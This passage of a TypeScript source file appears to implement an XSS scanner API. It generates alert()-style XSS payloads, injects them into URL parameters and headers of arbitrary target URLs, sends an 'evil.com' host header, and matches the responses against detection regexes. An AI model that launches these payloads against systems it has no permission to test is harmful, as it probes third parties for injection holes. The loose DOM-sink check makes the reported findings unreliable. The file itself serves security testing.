        id: `GEN-DOM-${String(idCounter++).padStart(4, '0')}`,
        payload: dp.p,
        category: 'dom-based',
        context: dp.ctx,
        browser: ['all'],
        description: `DOM pattern: ${dp.p.substring(0, 35)}`,
        severity: 'high',
        bypassTechnique: 'dom-pattern',
        requiresInteraction: false,
        cspBypass: false
      });
    }
  }

  // Fill remaining with random useful variations
  while (additional.length < 1020) {
    const randType = Math.floor(Math.random() * 5);
    let payload = '';
    
    switch(randType) {
      case 0:
        payload = `<img src=${Math.random().toString(36).substring(7)} onerror=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 1:
        payload = `<svg/onload=alert(${Math.floor(Math.random() * 100)})>`;
        break;
      case 2:
        payload = `<script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 3:
        payload = `'"><script>alert(${Math.floor(Math.random() * 100)})</script>`;
        break;
      case 4:
        payload = `javascript:alert(${Math.floor(Math.random() * 100)})`;
        break;
    }
    
    additional.push({
      id: `GEN-RND-${String(idCounter++).padStart(4, '0')}`,
      payload,
      category: 'generated',
      context: ['html'],
      browser: ['all'],
      description: 'Generated random variation',
      severity: 'high',
      bypassTechnique: 'random-variation',
      requiresInteraction: payload.includes('javascript:') || payload.includes('onclick'),
      cspBypass: payload.includes('javascript:')
    });
  }

  return additional;
}

// Complete payload database
const COMPLETE_PAYLOADS: XssPayload[] = [...XSS_PAYLOADS, ...generateAdditionalPayloads()];

// ============================================================================
// XSS Scanner Class
// ============================================================================

class XSSScanner {
  private timeout: number;
  private marker: string;

  constructor(timeout: number = 10000) {
    this.timeout = timeout;
    this.marker = `XSS_${Date.now().toString(36)}_${Math.random().toString(36).substr(2, 8)}`;
  }

  /**
   * Main scan method - performs comprehensive XSS testing
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    const vulnerabilities: Vulnerability[] = [];
    
    try {
      const url = new URL(request.target);
      
      // Extract parameters to test
      const paramsToTest = this.extractParameters(url, request.params);
      
      let testedPayloads = 0;
      const contextsTested: Set<string> = new Set();
      
      // Test each parameter
      for (const param of paramsToTest) {
        const relevantPayloads = this.selectRelevantPayloads(param.name, request.contexts);
        
        for (const payload of relevantPayloads) {
          testedPayloads++;
          
          try {
            const result = await this.testParameter(url, param, payload, request);
            if (result) {
              vulnerabilities.push(result);
              result.context.split(',').forEach(c => contextsTested.add(c.trim()));
              
              // Stop testing critical findings for this parameter
              if (result.severity === 'critical' && result.confidence > 0.9) {
                break;
              }
            }
          } catch (error) {
            continue;
          }
        }
        
        // Test header-based XSS
        const headerResults = await this.testHeaders(url, request);
        vulnerabilities.push(...headerResults);
      }
      
      return {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: paramsToTest.length,
        testedPayloads,
        contextsTested: Array.from(contextsTested)
      };
    } catch (error) {
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        contextsTested: [],
        error: error instanceof Error ? error.message : 'Unknown error'
      };
    }
  }

  /**
   * Extract parameters from URL and custom params
   */
  private extractParameters(
    url: URL,
    customParams?: Record<string, string>
  ): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value });
      });
    }
    
    return params;
  }

  /**
   * Select relevant payloads based on context
   */
  private selectRelevantPayloads(
    paramName: string,
    contexts?: string[]
  ): XssPayload[] {
    let payloads = COMPLETE_PAYLOADS;
    
    // Filter by context if specified
    if (contexts && contexts.length > 0) {
      payloads = payloads.filter(p =>
        p.context.some(c => contexts.includes(c))
      );
    }
    
    // Prioritize by severity and non-interaction requirement
    payloads.sort((a, b) => {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
      const aScore = (severityOrder[a.severity] || 5) + (a.requiresInteraction ? 10 : 0);
      const bScore = (severityOrder[b.severity] || 5) + (b.requiresInteraction ? 10 : 0);
      return aScore - bScore;
    });
    
    // Return top payloads for reasonable scan time
    return payloads.slice(0, 200);
  }

  /**
   * Test parameter with specific payload
   */
  private async testParameter(
    url: URL,
    param: { name: string; value: string },
    payload: XssPayload,
    request: ScanRequest
  ): Promise<Vulnerability | null> {
    const testUrl = new URL(url.toString());
    const injectedValue = this.marker + payload.payload + this.marker;
    testUrl.searchParams.set(param.name, injectedValue);
    
    // Send test request
    const response = await this.sendRequest(testUrl.toString(), request.method || 'GET');
    
    // Analyze response for XSS indicators
    const analysis = this.analyzeResponse(response.body || '', payload);
    
    if (analysis.isVulnerable) {
      return {
        id: `xss-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: 'xss',
        subtype: payload.category,
        parameter: param.name,
        payload: payload.payload,
        evidence: analysis.evidence,
        confidence: analysis.confidence,
        severity: payload.severity,
        context: payload.context.join(', '),
        remediation: this.getRemediation(payload.category),
        requestUrl: testUrl.toString(),
        responseSnippet: response.body?.substring(0, 500) || '',
        domBased: payload.category === 'dom-based'
      };
    }
    
    return null;
  }

  /**
   * Test XSS via HTTP headers
   */
  private async testHeaders(
    url: URL,
    request: ScanRequest
  ): Promise<Vulnerability[]> {
    const vulns: Vulnerability[] = [];
    const headerPayloads = COMPLETE_PAYLOADS.filter(p => 
      p.category === 'script-tag' || p.category === 'event-handler'
    ).slice(0, 10);
    
    const headersToTest = [
      { name: 'User-Agent', value: '' },
      { name: 'Referer', value: url.toString() },
      { name: 'X-Forwarded-Host', value: 'evil.com' },
    ];
    
    for (const header of headersToTest) {
      for (const payload of headerPayloads.slice(0, 3)) {
        try {
          const response = await this.sendRequest(
            url.toString(),
            'GET',
            { [header.name]: header.value + payload.payload }
          );
          
          if ((response.body || '').includes(payload.payload)) {
            vulns.push({
              id: `xss-hdr-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
              type: 'xss_header',
              subtype: 'header_injection',
              parameter: header.name,
              payload: payload.payload,
              evidence: 'Payload reflected in response',
              confidence: 0.65,
              severity: 'high',
              context: 'header',
              remediation: 'Encode all header values before use in HTML output.',
              requestUrl: url.toString(),
              responseSnippet: response.body?.substring(0, 500) || '',
              domBased: false
            });
          }
        } catch (error) {
          continue;
        }
      }
    }
    
    return vulns;
  }

  /**
   * Send HTTP request
   */
  private async sendRequest(
    url: string,
    method: string = 'GET',
    customHeaders?: Record<string, string>
  ): Promise<{ status: number; headers: Headers; body?: string }> {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);
    
    try {
      const headers: Record<string, string> = {
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 SecurityAudit/1.0',
        ...customHeaders
      };
      
      const response = await fetch(url, {
        method,
        headers,
        signal: controller.signal,
        redirect: 'manual'
      });
      
      const body = await response.text();
      clearTimeout(timeoutId);
      
      return { status: response.status, headers: response.headers, body };
    } catch (error) {
      clearTimeout(timeoutId);
      throw error;
    }
  }

  /**
   * Analyze response for XSS indicators
   */
  private analyzeResponse(body: string, payload: XssPayload): {
    isVulnerable: boolean;
    evidence: string;
    confidence: number;
  } {
    // Check if our marker is present (payload was injected)
    if (!body.includes(this.marker)) {
      return { isVulnerable: false, evidence: '', confidence: 0 };
    }
    
    // Check for direct reflection of dangerous patterns
    const dangerousPatterns = [
      /<script[^>]*>.*?<\/script>/gis,
      /on\w+\s*=\s*['"]?[^'"]*alert/gi,
      /on\w+\s*=\s*['"]?[^'"]*(?:prompt|confirm|eval)/gi,
      /javascript\s*:/gi,
      /data\s*:\s*text\/html/gi,
      /<svg[^>]*on\w+/gi,
      /<img[^>]*onerror/gi,
      /<body[^>]*on\w+/gi,
      /<iframe[^>]*(?:srcdoc|javascript)/gi,
      /expression\s*\(/gi,
      /vbscript\s*:/gi,
      /<object[^>]*data\s*=/gi,
      /<embed[^>]*src\s*=/gi,
    ];
    
    for (const pattern of dangerousPatterns) {
      const matches = body.match(pattern);
      if (matches && matches.length > 0) {
        // Check if match contains our marker (indicating it's from our injection)
        const matchWithContext = matches.find(m => m.includes(this.marker));
        if (matchWithContext) {
          return {
            isVulnerable: true,
            evidence: `Dangerous pattern detected: ${matchWithContext.substring(0, 200)}`,
            confidence: 0.85
          };
        }
      }
    }
    
    // Check for unescaped reflection
    const cleanPayload = payload.payload.replace(/[<>]/g, '');
    if (body.includes(cleanPayload) && (payload.payload.includes('<') || payload.payload.includes('>'))) {
      // Payload partially reflected but might be escaped
      return {
        isVulnerable: true,
        evidence: 'Possible partial reflection detected',
        confidence: 0.5
      };
    }
    
    // Check for DOM-based XSS sinks in source
    const domSinks = [
      /\.innerHTML\s*=/,
      /\.outerHTML\s*=/,
      /document\.write\(/,
      /document\.writeln\(/,
      /jQuery|jQuery|\$\(/,
      /\.html\(/,
      /\.append\(/,
      /after\(|before\(|insertAfter\(|insertBefore\(/,
      /eval\(/,
      /setTimeout\(\s*['"]/,
      /setInterval\(\s*['"]/,
      /location\s*[.=]/,
      /location\.href\s*=/,
      /location\.replace\(/,
      /location\.assign\(/,
    ];
    
    for (const sink of domSinks) {
      if (sink.test(body)) {
        return {
          isVulnerable: true,
          evidence: `Potential DOM-based XSS sink found: ${sink.source}`,
          confidence: 0.45
        };
      }
    }
    
    return { isVulnerable: false, evidence: '', confidence: 0 };
  }

  /**
   * Calculate vulnerability summary
   */
  private calculateSummary(vulnerabilities: Vulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length,
      info: vulnerabilities.filter(v => v.severity === 'info').length
    };
  }

  /**
   * Get remediation advice
   */
  private getRemediation(category: string): string {
    const remediations: Record<string, string> = {
      'script-tag': 'Use output encoding (HTML entity encoding) for all user input displayed in HTML. Implement Content Security Policy (CSP).',
      'event-handler': 'Encode user input before including in HTML attributes. Use allowlists for attribute values. Avoid inline event handlers.',
      'svg': 'Sanitize SVG content. Use a whitelist approach for allowed SVG elements and attributes. Consider using a sanitization library like DOMPurify.',
      'javascript-uri': 'Never allow user-controlled data in href, src, or action attributes without validation. Use allowlists for URLs.',
      'data-uri': 'Restrict data: URIs in user-controlled content. Validate and sanitize all URL inputs.',
      'attribute': 'Use proper output encoding for the specific context (HTML attribute encoding). Quote all attribute values.',
      'bypass': 'Implement defense-in-depth: output encoding, CSP, input validation, and WAF rules. Keep security libraries updated.',
      'polyglot': 'Context-aware encoding is essential. Determine where user input will be used and apply appropriate encoding.',
      'mxss': 'Use secure parsing libraries that handle HTML consistently. Test with different browsers and parsers.',
      'csp-bypass': 'Review and strengthen CSP policy. Use strict directives. Avoid whitelisting unsafe sources.',
      'dom-based': 'Avoid dangerous JavaScript sinks (innerHTML, document.write, etc.). Use safe alternatives like textContent or DOM APIs.',
      'encoded': 'Decode and validate input before processing. Apply output encoding at the point of rendering.',
      'embedded-content': 'Restrict embedded content sources. Use CSP object-src and frame-src directives.',
      'generated': 'Apply consistent output encoding across all contexts. Implement comprehensive input validation.'
    };
    
    return remediations[category] || 'Implement proper output encoding based on context. Use Content Security Policy. Validate and sanitize all user inputs.';
  }

  /**
   * Get payload statistics
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number>; byContext: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    const byContext: Record<string, number> = {};
    
    for (const payload of COMPLETE_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      for (const ctx of payload.context) {
        byContext[ctx] = (byContext[ctx] || 0) + 1;
      }
    }
    
    return { total: COMPLETE_PAYLOADS.length, byCategory, byContext };
  }

  /**
   * List available contexts
   */
  getContexts(): string[] {
    const contexts = new Set(COMPLETE_PAYLOADS.flatMap(p => p.context));
    return Array.from(contexts);
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new XSSScanner();

console.log('[XSS Scanner] Starting server on port 3041...');
console.log(`[XSS Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);

serve({
  port: 3041,
  fetch(req: Request): Response {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'xss-scanner',
        version: '1.0.0',
        payloadCount: scanner.getPayloadStats().total,
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/contexts') {
      return Response.json({
        success: true,
        data: scanner.getContexts()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[XSS Scanner] Starting scan: ${body.target}`);
        
        const result = await scanner.scan(body);
        
        console.log(`[XSS Scanner] Scan complete: ${result.vulnerabilities.length} vulnerabilities found`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan endpoint
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        // Limit to most effective payloads
        body.contexts = ['html', 'attribute-value'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Payload list endpoint
    if (url.pathname === '/api/payloads') {
      const page = parseInt(url.searchParams.get('page') || '1');
      const limit = parseInt(url.searchParams.get('limit') || '50');
      const category = url.searchParams.get('category');
      
      let payloads = COMPLETE_PAYLOADS;
      if (category) {
        payloads = payloads.filter(p => p.category === category);
      }
      
      const start = (page - 1) * limit;
      return Response.json({
        success: true,
        data: {
          payloads: payloads.slice(start, start + limit),
          pagination: {
            page,
            limit,
            total: payloads.length,
            pages: Math.ceil(payloads.length / limit)
          }
        }
      }, { headers: corsHeaders });
    }

    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: ['/health', '/api/stats', '/api/contexts', '/api/scan', '/api/quick-scan', '/api/payloads']
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[XSS Scanner] Server ready at http://localhost:3041');
